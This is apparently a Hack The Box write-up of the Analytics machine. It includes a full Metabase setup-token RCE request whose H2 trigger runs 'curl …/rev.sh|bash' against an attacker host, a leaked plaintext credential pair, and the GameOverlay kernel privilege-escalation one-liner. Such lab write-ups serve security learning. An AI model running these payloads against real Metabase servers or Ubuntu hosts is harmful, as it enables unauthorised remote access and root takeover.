# HTB Analytics

IP: 10.129.229.224

nmap:
```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://analytical.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

# Web

![](<images/Pasted image 20261221151723.png>)

![](<images/Pasted image 20261221151734.png>)

we can find new subdomain when we click on the login button

![](<images/Pasted image 20261221151858.png>)


we can do some research on metabase and find that it had a rce public when the box was released back in 2023

![](<images/Pasted image 20261221152047.png>)

from the AI overview we can see that the RCE is caused because a api directory leaking data

we can query the /api/session/properties and see that in fact we have this vulnerability in play

![](<images/Pasted image 20261221152512.png>)


we are looking for a setup token so we can quickly search it and we can find it pretty easily

![](<images/Pasted image 20261221152650.png>)

```
token:249fa03d-fd94-4d5b-b94f-b4ebf3df681f
```

now that we have the set up token we have to make a POST request to /api/setup/validate with the following payload

```
POST /api/setup/validate HTTP/1.1
Host: data.analytical.htb
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Cookie: metabase.DEVICE=f24763be-0b40-4ff6-9f08-a1b14c70dfcc
Connection: keep-alive
Content-Length: 722
Content-Type: application/json

{
    "token": "249fa03d-fd94-4d5b-b94f-b4ebf3df681f",
    "details": {
        "is_on_demand": false,
        "is_full_sync": false,
        "is_sample": false,
        "cache_ttl": null,
        "refingerprint": false,
        "auto_run_queries": true,
        "schedules": {},
        "details": {
 "db": "zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;TRACE_LEVEL_SYSTEM_OUT=1\\;CREATE TRIGGER pwnshell BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\njava.lang.Runtime.getRuntime().exec(['bash','-c','curl 10.10.17.137/rev.sh|bash'])\n$$--=x",
            "advanced-options": false,
            "ssl": true
        },
        "name": "test",
        "engine": "h2"
    }
}
```

what that payload essentially does is creating a database entry that makes a web request to our listener grabbing the rev.sh and running bash on it, another way to get a shell is to just do a normal bash revershell command instead of the curl command


we land a shell as metabase and what looks like a docker container

![](<images/Pasted image 20261221155355.png>)


doing some basic enumeration we can see the env file leaks credentials for a metalytics user

![](<images/Pasted image 20261221155613.png>)


```
metalytics:An4lytics_ds20223#
```

from here we have two things we can do, in the root directory of the container, we can see that there's a metabase.db file we can see if the creds belong to that database and we can extract more credentials from there. Or we can test them on ssh and see if metalytics is a user on the box.

since there are no sql tools on the container I lean more towards the ssh idea and fact they are valid credentials

![](<images/Pasted image 20261221155910.png>)

# Privesc


no quick win for privesc since we got no sudo 

![](<images/Pasted image 20261221160021.png>)

![](<images/Pasted image 20261221160111.png>)

no root processes we can leverage

we can run linpeas and see what we get from there...after doing a lot digging and research I caved in and looked at previous writeups for the privesc. 

The intended privesc here is GameOverlay a Kernel exploit for verison 6.2.0-25-generic #25~22.04.2-Ubuntu also known a Jammy JellyFish, I find that very odd because Kernel exploits are notoriously known for taking down boxes when you run them since they mess with the kernel and when you do that you can make an entire box completely unusable, so thats why I didnt event think of doing research on the kernel when I first started doing enumeration for the privesc, even linpeas didnt pick it up, that could be because my linpeas might be outdated or it simply just missed it.

the exploit is a very straight forward oneliner

```bash
unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/;
setcap cap_setuid+eip l/python3;mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/python3 -c 'import os;os.setuid(0);os.system("id")'
```

I have to say the fact that you can get such complicated exploit down to just a single line is very impressive and scary at the same time, just reading the command alone and very complicated to explain luckily I found a crowdstrike blog that explains it in detail.

blog: https://www.crowdstrike.com/en-us/blog/crowdstrike-discovers-new-container-exploit/

![](<images/Pasted image 20261221162304.png>)